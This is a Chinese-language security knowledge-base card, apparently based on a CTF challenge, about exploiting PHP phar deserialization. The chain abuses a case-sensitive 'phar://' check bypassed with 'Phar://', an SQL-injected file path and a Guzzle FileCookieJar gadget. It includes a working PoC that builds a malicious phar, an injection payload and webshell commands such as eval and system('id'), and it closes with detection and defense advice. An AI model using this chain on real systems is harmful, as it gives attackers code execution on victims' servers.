---
id: web-php-deserialization-phar-file-get-contents-db-path-case-bypass-guzzle-filecookiejar-webshell
title: file_get_contents 读 DB 存储路径二阶触发 phar 反序列化：substr 前缀检查大小写敏感被 Phar:// 绕过，Guzzle FileCookieJar 析构写 webshell
type: scenario
domain: web
path: web/php/deserialization
technique: phar-file-get-contents-db-filepath-case-bypass-guzzle-filecookiejar-write
tags:
- php
- phar
- deserialization
- guzzle
- filecookiejar
- file-get-contents
- case-bypass
- webshell
- pop-chain
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1390
  verified_at: '2026-12-19T18:03:55+08:00'
  notes: 已对照原文核对：UsersController 源码中 substr(->filepath,0,7)=='phar://' 检查与 file_get_contents、PHP wrapper scheme 大小写不敏感（原文字母大小写与大写 PHP://FILTER/FILE:// 示例）、Phar 文件 setMetadata()+setStub+addFromString(lilac) 构造、上传后以 Phar:///.../uploads/lilac.jpg/lilac 触发、FileCookieJar(filename=web/assets/lilac.php)+SetCookie Domain 放 <?php eval($_REQUEST[1])?>、反序列化成功标志为返回 phar 内文件内容 lilac、\x00 序列化坑点均与原文一致；卡片标题/别名/正文不含比赛名与题目名、不含题目地址/文章ID/来源URL。原文无受影响版本，未设 affected_versions。dedup 复查：同 gadget 候选为 Showdoc is_writable 直接参数触发（单阶），本条为 DB 存储 filepath 二阶触发 + 大小写绕过前缀检查，触发/PoC 不同，dedup_review 理由成立，保留。
url: /docs/web/php/deserialization/web-php-deserialization-phar-file-get-contents-db-path-case-bypass-guzzle-filecookiejar-webshell/
draft: false
kb_aliases:
- Phar:// 大小写绕过前缀检查
- file_get_contents 触发 phar 反序列化
- 二阶 phar 触发（DB 存储路径）
- Guzzle FileCookieJar 写 webshell
- SetCookie Domain 携带 PHP 代码
---

# 一句话结论

漏洞代码对数据库中存储的 `filepath` 先做 `substr($p, 0, 7) == 'phar://'` 的大小写敏感前缀检查再 `file_get_contents($p)`：用前面 SQL 注入把 `filepath` 覆盖成 `Phar://<上传的 jpg 绝对路径>/<phar 内文件名>`，大写 `P` 绕过检查（PHP 流包装器协议名不区分大小写），`file_get_contents` 打开 phar 时自动反序列化 metadata；metadata 为 GuzzleHttp\Cookie\FileCookieJar + SetCookie（`Domain` 放 `<?php eval($_REQUEST[1])?>`），析构 `save()` 把该值写入 Yii `web/assets/` 下的 `.php` 文件形成 webshell。

# 原理

- **二阶触发**：`filepath` 是用户在 upload 时写进 `users` 表的值（经 SQL 注入字段覆盖控制，见关联卡），show 路由才从 DB 取出传给 `file_get_contents`；请求参数里不必出现 `phar`，检查的是持久化后的数据库值。
- **大小写绕过前缀检查**：原文代码 `if (substr($model->filepath, 0,7)=='phar://')` 用区分大小写的 `==` 比较；而 PHP 对 stream wrapper 的 scheme 解析不区分大小写，`Phar://`、`PHP://FILTER/...`、`FILE:///etc/hostname` 都可用（原文用 `readfile("PHP://FILTER/convert.BASE64-ENCODE/resource=/etc/hostname")` 佐证），因此 `Phar://...` 通过检查进入 `file_get_contents`。
- **phar 自动反序列化**：打开 `phar://` 路径时 PHP 会解析 PHAR manifest 并 `unserialize()` 其中的 metadata（PHP < 8 默认行为），无需 `include` 或显式 unserialize；`file_get_contents` 即触发器。
- **POP 链（Guzzle FileCookieJar）**：`GuzzleHttp\Cookie\FileCookieJar::__destruct()` 调用 `save($this->filename)`，把 `$this->cookies` 中的 SetCookie `json_encode` 后 `file_put_contents` 到 `$this->filename`（可写目录如 Yii 脚手架 `${ROOT}/web/assets`）。把 `FileCookieJar(filename=<web 路径>.php)` 通过 `setCookie(new SetCookie(['Domain' => '<?php eval($_REQUEST[1])?>', ...]))` 装配好，序列化后作为 phar metadata；反序列化恢复对象，脚本结束后析构执行，写入的文件里 JSON 文本中夹带可被 PHP 解析执行的 `<?php ... ?>` 段。
- **为什么成立**：攻击者可控的数据库字段最终成为文件函数路径（二阶注入）；前缀过滤只比较字面小写且未规范化 scheme；PHP 流包装器协议名大小写不敏感；vendor 中存在带「析构写文件」能力的 Guzzle gadget；assets 目录可写且 web 可访问。

# 触发条件

- 应用存在把用户可控路径（此处为 DB 存储、经 SQL 注入覆盖的 `filepath`）传入 `file_get_contents` 等文件函数的入口。
- 有 `phar://` 前缀/关键词过滤，但实现区分大小写（如 `substr(...)=='phar://'`）且未做大小写归一化或禁用 wrapper。
- PHP 版本会自动反序列化 PHAR metadata（PHP < 8；演示环境按经典 phar 利用）。
- target vendor 存在 Guzzle `FileCookieJar`/`SetCookie`；Web 根下存在可写目录（如 Yii 脚手架 `web/assets`）且可执行写入的 `.php`。
- 攻击者可上传任意内容文件（仅改扩展名即可，如 `.jpg`），并能知道其绝对路径（SQL 注入读配置得 web 根 + 上传相对路径）。
- 可先把恶意 phar 内容作为图片上传（`UploadedFile` 扩展名取文件名扩展名，jpg 即可）。

# 利用步骤

1. 本地用 `vendor/autoload.php` 生成 phar：`$obj = new FileCookieJar('/var/www/html/.../web/assets/lilac.php'); $obj->setCookie(new SetCookie(['Name'=>'foo','Value'=>'bar','Domain'=>'<?php eval($_REQUEST[1])?>','Expires'=>time()+0x100,'Discard'=>false]));`，然后把 `$obj` 直接 `setMetadata($obj)`（也可先 `serialize($obj)` 保存备用），stub 用 `<?php __HALT_COMPILER(); ?>`，添加一个内部文件（如 `lilac`）后输出 `lilac.phar`。
2. 上传 `lilac.phar`（以普通图片文件名如 `lilac.jpg` 提交），得到它在 `uploads/` 下的绝对/相对位置。
3. 用 SQL 注入字段覆盖把当前用户 `filepath` 设为 `Phar:///var/www/html/<web根>/uploads/lilac.jpg/lilac`（`Phar://` 大写 P 绕过 `substr(...)=='phar://'` 检查）。
4. 访问 show 路由：`file_get_contents($model->filepath)` 打开 phar → metadata 反序列化 → 脚本结束 `FileCookieJar::__destruct` → `save()` 把 SetCookie 的 `Domain` 值写入 `web/assets/lilac.php`。
5. 请求 `https://<target>/assets/lilac.php?1=phpinfo();` 验证代码执行（原文验证标志：反序列化成功时 show 页面会返回 phar 内部文件内容 `lilac`）。
6. 坑：PHP 序列化串含 `\x00`（private 属性），复制 payload 时会被截断，应直接写文件/用 `setMetadata($obj)` 生成 phar；assets 目录必须可写。

# PoC

```php
<?php
require __DIR__ . '/vendor/autoload.php';
use GuzzleHttp\Cookie\FileCookieJar;
use GuzzleHttp\Cookie\SetCookie;

$payload = '<?php eval($_REQUEST[1])?>';
$obj = new FileCookieJar('/var/www/html/<webroot>/web/assets/lilac.php');
$c = new SetCookie([
    'Name' => 'foo',
    'Value' => 'bar',
    'Domain' => $payload,
    'Expires' => time()+0x100,
    'Discard' => false,
]);
$obj->setCookie($c);

$phar_filename = "lilac.phar";
@unlink($phar_filename);
$phar = new Phar($phar_filename);
$phar->startBuffering();
$phar->setStub("<?php __HALT_COMPILER(); ?>");
$phar->setMetadata($obj);
$phar->addFromString("lilac", "lilac");
$phar->stopBuffering();
// 上传时改名为 lilac.jpg
```

```text
# 用 SQL 字段覆盖把 filepath 设为 Phar:// 路径（大写 P 绕过 substr == 'phar://'）
UploadForm[name]=1',filepath='Phar:///var/www/html/<webroot>/uploads/lilac.jpg/lilac',username='lilac
filename=whatever

# 访问 show 路由触发；再访问 webshell：
GET /assets/lilac.php?1=system('id');
```

# 变体与关联

- 触发函数变体：`file_get_contents` 之外，`readfile`/`include`/`filesize`/`getimagesize` 等打开 wrapper 的文件函数同样触发 phar metadata 反序列化。
- 前缀绕过变体：除大小写（`Phar://`/`PHAR://`）外，还可用 `compress.zlib://phar://...`、`php://filter/resource=phar://...` 等嵌套 wrapper（见 [[web-php-deserialization-phar-prefix-wrapper-bypass]]）。
- gadget 变体：同一 FileCookieJar 链可用 `SetCookie` 的其它字段承载 PHP 代码（如 `Expires`，见 [[web-php-deserialization-showdoc-new-is-writeable-phar-guzzle-filecookiejar-webshell]]）；也可换其他析构写文件 POP 链。
- 关联：[[web-generic-sqli-update-duplicate-assignment-override-app-filepath-arbitrary-read]]（SQL 字段覆盖把 filepath 置为任意路径/Phar 路径的前一步）、[[web-php-deserialization-laravel918-guzzle-filecookiejar-save-file-write]]、[[web-php-deserialization-phpbb-validate-config-switch-fallthrough-phar-guzzle-webshell]]。
- 边界：PHP 8.0+ 不自动反序列化 phar metadata；`phar` wrapper 被 unregister/禁用；前缀检查改为大小写不敏感或对 scheme 归一化后比较；assets 不可写或 `.php` 不执行。

# 检测与防御

- 修复：不要用 `==` 比较 scheme；先对路径做解码与规范化，再 `strtolower` 后判断 scheme，拒绝任何 `phar`（含嵌套）；不需要时 `stream_wrapper_unregister('phar')` 并禁用 `phar.readonly=0` 之外的场景。
- 修复：`filepath` 等 DB 字段做白名单（限制在 uploads 目录、禁止伪协议），文件读取前 `realpath` 校验。
- 修复：升级到 PHP 8+（不再自动反序列化 phar metadata），phar 校验内容签名。
- 检测：请求/日志中出现 `Phar://`、`PHAR://`、`phar://` 大小写变体；上传 JPEG 中出现 `__HALT_COMPILER();`；assets 目录下出现新 `.php` 文件；`file_get_contents` 打开 phar 引发的反序列化告警。
